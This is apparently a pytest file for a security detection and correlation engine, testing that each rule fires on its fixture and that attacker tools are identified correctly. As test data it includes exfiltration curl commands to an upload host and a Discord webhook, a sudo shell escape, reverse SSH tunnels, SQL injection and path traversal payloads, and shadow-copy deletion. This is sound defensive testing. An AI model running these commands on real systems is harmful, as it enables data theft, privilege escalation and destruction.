from datetime import datetime, timezone
from itertools import combinations, product
from pathlib import Path
import re
import uuid

import pytest
import pytest_asyncio
import redis.asyncio as redis
from urllib.parse import urlsplit, urlunsplit
import os

from app.engine.correlator import Correlator, load_rules
from app.engine.tool_identifier import identify_tool
from app.normalizer.decoders import decode_event
from app.schemas.events import SecurityEvent

RULES_DIR = Path("/app/rules") if Path("/app/rules").is_dir() else Path(__file__).resolve().parents[2] / ".." / "rules"


@pytest_asyncio.fixture
async def redis_store():
    configured = os.getenv("TEST_REDIS_URL", os.getenv("REDIS_URL", "redis://localhost:6379/0"))
    parts = urlsplit(configured)
    client = redis.from_url(urlunsplit((parts.scheme, parts.netloc, "/13", parts.query, parts.fragment)), decode_responses=True)
    await client.flushdb()
    yield client
    await client.flushdb()
    await client.aclose()


def ev(category="process", **fields):
    fields["event.category"] = category
    fields.setdefault("timestamp", datetime.now(timezone.utc).isoformat())
    return decode_event(fields)


def _candidate_payload(fields):
    payload = {"host": {"name": "fixture-host", "os": "linux"}, "source": {"ip": "198.51.100.200"}, "user": {"name": "fixture-user"}}
    for path, value in fields.items():
        if path.startswith("event."):
            payload[path] = value
            continue
        if path == "dns.question.name": path = "dns.query_name"
        if path == "dns.question.type": path = "dns.query_type"
        target = payload
        pieces = path.split(".")
        for piece in pieces[:-1]: target = target.setdefault(piece, {})
        target[pieces[-1]] = value
    return payload


def _selector_candidate_values(selector):
    samples = ("/.env", "/search?q=UNION SELECT", "/../../etc/passwd", "/search?q=%3Bid%3B", "sqlmap/1.8", "ffuf/2.1", "whoami", "id", "uname -a", "nltest /domain_trusts", "net group Domain Admins", "systeminfo", "XMAS", "A" * 48 + ".example.test", "MSSQLSvc/sql.example.test", "sh", "bash", "example.test")
    result = []
    for spec, expected in selector.items():
        parts = spec.split("|")
        field, modifiers = parts[0], set(parts[1:])
        if isinstance(expected, dict): expected = next((expected[key] for key in ("in", "contains", "startswith", "endswith", "re", "regex") if key in expected), [])
        options = expected if isinstance(expected, list) else [expected]
        if "exists" in modifiers: value = "fixture-present"
        elif "re" in modifiers or "regex" in modifiers:
            pattern = str(options[0]) if options else ""
            value = next((sample for sample in samples if re.search(pattern, sample, re.I)), "A" * 48 + ".example.test")
        elif "all" in modifiers: value = " ".join(str(item) for item in options)
        else: value = options[0] if options else ""
        if field == "dns.question.name": field = "dns.query_name"
        if field == "dns.question.type": field = "dns.query_type"
        result.append((field, value, modifiers))
    return result


def _matching_fixture(rule):
    detection = rule.get("detection") or {}
    selectors = {name: value for name, value in detection.items() if name != "condition" and isinstance(value, dict)}
    if not selectors: selectors = {"selection": rule.get("selection", {})}
    condition = str(detection.get("condition") or rule.get("condition") or "selection")
    excluded = set(re.findall(r"\bnot\s+([A-Za-z_][A-Za-z0-9_]*)", condition, re.I))
    names = [name for name in selectors if name not in excluded] or list(selectors)
    for size in range(1, len(names) + 1):
        for selected in combinations(names, size):
            entries = [entry for name in selected for entry in _selector_candidate_values(selectors[name])]
            grouped = {}
            for field, value, modifiers in entries: grouped.setdefault(field, []).append((value, modifiers))
            paths, choices = [], []
            for field, pairs in grouped.items():
                paths.append(field)
                unique = list(dict.fromkeys(value for value, _ in pairs))
                choices.append([" ".join(str(value) for value in unique)] if any("contains" in mods for _, mods in pairs) else unique)
            for candidate_values in product(*choices):
                fields = dict(zip(paths, candidate_values))
                defaults = {"host.name": "fixture-host", "host.os": "linux", "source.ip": "198.51.100.200", "user.name": "fixture-user"}
                if fields.get("event.category") == "web": defaults["http.path"] = "/fixture"
                if fields.get("event.category") == "network": defaults.update({"destination.port": 8080, "destination.ip": "192.0.2.200"})
                for field, value in defaults.items(): fields.setdefault(field, value)
                payload = _candidate_payload(fields)
                # Fixtures model already-normalized SecurityEvents.  decode_event has
                # event-code-specific behavior that is separately covered by decoder tests.
                candidate = SecurityEvent.model_validate(payload)
                rule_id = str(rule.get("rule_id"))
                # Keep the staging directory in an argument position: 8105 detects
                # binaries launched directly from temporary paths.
                if rule_id == "8301" and candidate.process.command_line:
                    candidate.process.command_line = "tar -czf /tmp/fixture.tar.gz /home/fixture"
                    candidate.process.name = "tar"
                elif rule_id == "8502" and candidate.process.command_line:
                    candidate.process.command_line = "scp /tmp/fixture.tar.gz host:/tmp/"
                    candidate.process.name = "scp"
                if Correlator._rule_matches(candidate, rule): return candidate
    return None


def _vary_field(event, field, index):
    value = event.field_value(field)
    if value is None: return event
    if field.endswith("destination.port"): value = 2000 + index
    elif field.endswith("destination.ip"): value = f"192.0.2.{index + 1}"
    elif field.endswith("source.ip"): value = f"198.51.100.{index + 1}"
    elif field.endswith("http.path"): value = f"{value.rstrip('/')}/{index}"
    elif field.endswith("process.command_line"): value = f"{value} --fixture-{index}"
    elif field.endswith("user.name"): value = f"fixture-user-{index}"
    elif field.endswith("dns.query_name"): value = f"{index}.{value}"
    else: return event
    payload = event.model_dump(by_alias=True)
    pieces = field.split(".")
    target = payload
    for piece in pieces[:-1]: target = target.setdefault(piece, {})
    target[pieces[-1]] = value
    return SecurityEvent.model_validate(payload)


@pytest.mark.asyncio
async def test_every_standalone_rule_has_one_full_engine_fixture(redis_store):
    rules = load_rules(RULES_DIR)
    correlation_ids = {"2006", "4005", "9001"}
    tested = set()
    failures = []
    for rule in rules:
        rule_id = str(rule["rule_id"])
        if rule_id in correlation_ids or rule.get("correlation_window") or rule.get("correlation_type"):
            continue
        fixture = _matching_fixture(rule)
        if fixture is None:
            failures.append(f"{rule_id}: no event matched its declared selectors")
            continue
        tested.add(rule_id)
        attempts = max(
            int(rule.get("threshold", 1)),
            int(rule.get("distinct_threshold", 1) or 1),
            max([int(value) for value in rule.get("distinct_thresholds", [])] or [1]),
        )
        distinct_fields = rule.get("distinct_fields") or ([rule["distinct_field"]] if rule.get("distinct_field") else [])
        engine = Correlator(redis_store, rules)
        emitted = []
        await redis_store.flushdb()
        for index in range(attempts):
            item = fixture.model_copy(deep=True)
            for field in distinct_fields:
                item = _vary_field(item, field, index)
            item.event_id = str(uuid.uuid4())
            item.timestamp = datetime.now(timezone.utc)
            emitted.extend(await engine.evaluate(item))
        primary_ids = {alert.rule_id for alert in emitted if alert.rule_id != "9001"}
        if primary_ids != {rule_id}:
            failures.append(f"{rule_id}: expected only itself, emitted {sorted(primary_ids)}")
        elif any(alert.rule_number != int(rule_id) or alert.detected_tool != ("threat-intel-ioc" if rule_id == "9201" else "ueba-baseline-engine" if rule_id in {"9301", "9302"} else identify_tool(fixture)) for alert in emitted if alert.rule_id == rule_id):
            mismatches = [(alert.rule_id, alert.rule_number, alert.detected_tool) for alert in emitted if alert.rule_id == rule_id]
            failures.append(f"{rule_id}: alert identity or detected_tool did not match its fixture; expected number={rule_id}, tool={identify_tool(fixture)!r}, got={mismatches!r}")
    expected = {
        str(rule["rule_id"])
        for rule in rules
        if str(rule["rule_id"]) not in correlation_ids
        and not rule.get("correlation_window")
        and not rule.get("correlation_type")
    }
    assert not failures, "\n".join(failures)
    assert tested == expected


async def only_primary(engine, event, expected_rule, expected_tool):
    alerts = await engine.evaluate(event)
    primary = [alert for alert in alerts if alert.rule_id != "9001"]
    assert len(primary) == 1, [(alert.rule_id, alert.detected_tool) for alert in primary]
    assert primary[0].rule_number == expected_rule
    assert primary[0].detected_tool == expected_tool
    return primary[0]


@pytest.mark.asyncio
async def test_all_runtime_rule_files_load_and_rule_identity_is_available(redis_store):
    rules = load_rules(RULES_DIR)
    assert {str(rule["rule_id"]) for rule in rules} >= {
        "1001", "2001", "3001", "4001", "5001", "6001", "7001", "8001",
        "8101", "8201", "8301", "8401", "8501", "8601", "9001", "9101",
        "9201", "9301", "9302",
    }
    assert len({rule["rule_id"] for rule in rules}) == len(rules)
    assert len({rule.get("id") for rule in rules if rule.get("id")}) == len([rule for rule in rules if rule.get("id")])


@pytest.mark.asyncio
async def test_ssh_tunnel_and_reverse_tunnel_are_disjoint(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    for command in ("ssh -L 9000:localhost:9000 host", "ssh -D 1080 host", "ssh -i key host", "ssh -o StrictHostKeyChecking=no host", "ssh -o ProxyJump=jump host"):
        await only_primary(engine, ev(process={"name": "ssh", "command_line": command}), 8201, "ssh")
    await only_primary(engine, ev(process={"name": "ssh", "command_line": "ssh -R 9000:localhost:9000 host"}), 8401, "ssh")


@pytest.mark.asyncio
async def test_generic_upload_and_webhook_exfiltration_are_disjoint(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    await only_primary(engine, ev(process={"name": "curl", "command_line": "curl -T /tmp/archive.tgz https://upload.example.test"}), 8501, "curl")
    await only_primary(engine, ev(process={"name": "curl", "command_line": "curl --data-binary @/tmp/archive.tgz https://discord.com/api/webhooks/abc"}), 8503, "curl")


@pytest.mark.asyncio
async def test_sudo_shell_and_gtfobins_are_disjoint(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    await only_primary(engine, ev(process={"name": "sudo", "command_line": "sudo /bin/sh -i"}), 8001, "sudo")
    await only_primary(engine, ev(process={"name": "sudo", "command_line": r"sudo find . -exec /bin/sh \; -quit"}), 8003, "sudo")


@pytest.mark.asyncio
async def test_web_exploitation_payloads_have_one_primary_rule(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    cases = [
        ("/search?q=UNION%20SELECT%20password", "sqlmap/1.8", 4001, "sqlmap"),
        ("/../../etc/passwd", "ffuf/2.1", 4002, "ffuf"),
        ("/search?q=%3Bid%3B", "Mozilla/5.0", 4003, "unknown/native-shell"),
    ]
    for path, agent, rule_number, tool in cases:
        await only_primary(engine, ev("web", **{"http.path": path, "http.user_agent": agent, "source.ip": f"198.51.100.{rule_number % 250}"}), rule_number, tool)


@pytest.mark.asyncio
async def test_impact_tool_attribution_is_specific(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    await only_primary(engine, ev(process={"name": "vssadmin.exe", "command_line": "vssadmin.exe delete shadows /all /quiet"}), 8601, "vssadmin")
    await only_primary(engine, ev(process={"name": "openssl", "command_line": "openssl enc -aes-256-cbc -pass pass:secret /var/www/site"}), 8602, "openssl")


@pytest.mark.asyncio
async def test_single_user_bruteforce_and_password_spray_are_disjoint(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    final = None
    for index in range(10):
        final = ev("authentication", **{
            "source.ip": "198.51.100.40", "host.name": "auth-1",
            "user.name": f"user{index % 3}", "event.outcome": "failure",
        })
        alerts = await engine.evaluate(final)
    primary = [alert for alert in alerts if alert.rule_id != "9001"]
    assert [(alert.rule_number, alert.detected_tool) for alert in primary] == [(1002, "unknown/native-shell")]


@pytest.mark.asyncio
async def test_blocked_port_scan_and_c2_port_detection_are_disjoint(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    for index in range(15):
        port = 4444 if index == 0 else 2000 + index
        item = ev("network", **{
            "event.outcome": "blocked", "source.ip": "198.51.100.41",
            "destination.ip": f"192.0.2.{index + 1}", "destination.port": port,
        })
        alerts = await engine.evaluate(item)
    primary = [alert for alert in alerts if alert.rule_id != "9001"]
    assert [(alert.rule_number, alert.detected_tool) for alert in primary] == [(2001, "unknown/native-shell")]


@pytest.mark.asyncio
async def test_admin_share_access_is_owned_by_lateral_movement_rule(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    for index in range(5):
        item = decode_event({
            "EventID": "5140", "IpAddress": "198.51.100.42",
            "ShareName": r"\\*\ADMIN$", "Computer": "fileserver",
        })
        alerts = await engine.evaluate(item)
    primary = [alert for alert in alerts if alert.rule_id != "9001"]
    assert [(alert.rule_number, alert.detected_tool) for alert in primary] == [(8202, "unknown/native-shell")]


@pytest.mark.parametrize(("event", "expected"), [
    (ev(process={"name": "powershell.exe", "command_line": "powershell.exe -enc abc"}), "powershell.exe"),
    (ev(process={"name": "hydra", "command_line": "hydra -l root -P words ssh://host"}), "hydra"),
    (ev(process={"name": "wmiexec.py", "command_line": "wmiexec.py domain/user@host"}), "impacket-wmiexec"),
    (ev(process={"name": "PrintSpoofer.exe", "command_line": "PrintSpoofer.exe -i -c cmd"}), "PrintSpoofer"),
    (ev("web", **{"http.user_agent": "sqlmap/1.8.4#stable"}), "sqlmap"),
    (ev("dns", **{"dns.query_name": "x.trycloudflare.com"}), "cloudflared"),
    (ev(process={"name": r"C:\\Windows\\System32\\tar.exe", "command_line": "tar -xf archive.tar"}), "tar.exe"),
    (ev(process={}), "unknown/native-shell"),
])
def test_tool_attribution_is_stable(event, expected):
    assert identify_tool(event) == expected
